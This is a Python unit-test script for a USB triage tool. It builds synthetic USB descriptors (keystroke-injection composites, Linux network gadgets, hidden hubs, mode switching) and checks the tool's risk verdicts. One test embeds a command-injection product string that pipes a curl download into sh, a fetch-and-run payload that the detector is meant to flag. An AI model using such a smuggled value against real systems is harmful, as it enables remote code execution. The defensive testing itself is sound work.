#!/usr/bin/env python3
"""Unit checks for usb_triage descriptor parsing and risk scoring (no root)."""
import importlib.util
import struct
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
spec = importlib.util.spec_from_file_location("usb_triage", ROOT / "bin" / "usb_triage.py")
t = importlib.util.module_from_spec(spec)
spec.loader.exec_module(t)
fail = 0


def check(cond, msg):
    global fail
    print(("  PASS: " if cond else "  FAIL: ") + msg)
    fail |= not cond


def dev(vid, pid, cls=0):
    return struct.pack("<BBHBBBBHHHBBBB", 18, 1, 0x0200, cls, 0, 0, 64, vid, pid, 0x0100, 1, 2, 3, 1)


def cfg(*intfs):
    body = b"".join(intfs)
    return bytes([9, 2]) + struct.pack("<H", 9 + len(body)) + bytes([len(intfs), 1, 0, 0x80, 250]) + body


def intf(n, c, s, p, eps=((0x81, 3),)):
    b = bytes([9, 4, n, 0, len(eps), c, s, p, 0])
    if c == 3:
        b += bytes([9, 0x21, 0x11, 0x01, 0, 1, 0x22, 63, 0])
    for a, ty in eps:
        b += bytes([7, 5, a, ty, 64, 0, 10])
    return b


def snap(raw, **attrs):
    a = {"idVendor": None, "idProduct": None, "manufacturer": None, "product": None, "serial": "123"}
    p = t.parse_descriptors(raw)
    a["idVendor"], a["idProduct"] = p["device"]["idVendor"], p["device"]["idProduct"]
    a.update(attrs)
    return {"attrs": a, "parsed": p}


intel = t.load_intel()

# 1. plain flash drive
s = snap(dev(0x0781, 0x5567) + cfg(intf(0, 8, 6, 0x50, ((0x81, 2), (0x02, 2)))))
r = t.assess(s, "storage", intel, [])
check(r["verdict"] == "LOW", f"plain mass storage -> LOW (got {r['verdict']} {r['findings']})")

# 2. 'flash drive' that is HID keyboard + storage (Ducky/Bunny-style)
s = snap(dev(0x0781, 0x5567) + cfg(intf(0, 8, 6, 0x50, ((0x81, 2), (0x02, 2))), intf(1, 3, 1, 1)))
r = t.assess(s, "storage", intel, [])
check(r["verdict"] in ("HIGH", "CRITICAL") and r["capabilities"]["keyboard"], f"HID+MSC composite -> {r['verdict']}")

# 3. 'cable' that enumerates
s = snap(dev(0x05ac, 0x12a8) + cfg(intf(0, 3, 0, 0)))
r = t.assess(s, "cable", intel, [])
check(r["verdict"] == "CRITICAL", f"enumerating cable -> {r['verdict']}")

# 4. Pi Zero gadget with RNDIS + ACM
s = snap(dev(0x1d6b, 0x0104) + cfg(intf(0, 0xE0, 1, 3), intf(1, 2, 2, 1)), manufacturer="Linux 6.1 with 20980000.usb",
         product="Multifunction Composite Gadget")
r = t.assess(s, "storage", intel, [])
check(r["verdict"] == "CRITICAL" and r["capabilities"]["network"], f"Linux gadget RNDIS -> {r['verdict']}")

# 5. hidden hub in a 'flash drive'
s = snap(dev(0x05e3, 0x0608, cls=9) + cfg(intf(0, 9, 0, 0)))
r = t.assess(s, "storage", intel, [])
check(r["capabilities"]["hub"] and r["score"] >= 35, f"hidden hub flagged (score {r['score']})")

# 6. re-enumeration with identity change on the same port
s = snap(dev(0x0781, 0x5567) + cfg(intf(0, 8, 6, 0x50)))
ev = [{"event": "add", "vid": "0781", "pid": "5567", "name": "1-4"}, {"event": "remove", "name": "1-4"},
      {"event": "add", "vid": "046d", "pid": "c31c", "name": "1-4"}]
r = t.assess(s, "storage", intel, ev)
check(any("MODE SWITCH" in f["finding"] for f in r["findings"]), "identity change on same port -> MODE SWITCH")

# 6b. command-injection payload in USB strings
s = snap(dev(0x0781, 0x5567) + cfg(intf(0, 8, 6, 0x50)), product="Cruzer`curl x|sh`")
r = t.assess(s, "storage", intel, [])
check(any("shell command metacharacters" in f["finding"] for f in r["findings"]), "shell payload in product string flagged")

# 6c. user-space imager protocol findings feed the verdict
s = snap(dev(0x0781, 0x5567) + cfg(intf(0, 8, 6, 0x50)))
r = t.assess(s, "storage", intel, [], [{"severity": "CRITICAL", "finding": "CVE-2026-98232 (USB2Shell) exploit pattern"}])
check(r["verdict"] == "CRITICAL", f"protocol CRITICAL finding drives verdict ({r['verdict']})")

# 7. malformed descriptor
p = t.parse_descriptors(dev(1, 2) + b"\x00\x02\xff")
check(bool(p["anomalies"]), f"malformed descriptor detected: {p['anomalies']}")

# 8. live sysfs snapshot of this host's devices (read-only)
names = sorted(t.usb_device_names())
ok = True
for n in names:
    sn = t.snapshot(n)
    if sn["parsed"]["device"] is None:
        ok = False
        print(f"    could not parse {n}")
check(ok, f"parsed descriptors of {len(names)} attached devices via sysfs")
for n in names[:5]:
    sn = t.snapshot(n)
    a = sn["attrs"]
    ifs = [t.describe_interface(i) for c in sn["parsed"]["configs"] for i in c["interfaces"]]
    print(f"    {n:8} {a['idVendor']}:{a['idProduct']} {a['product']!s:30.30} {ifs}")

sys.exit(1 if fail else 0)
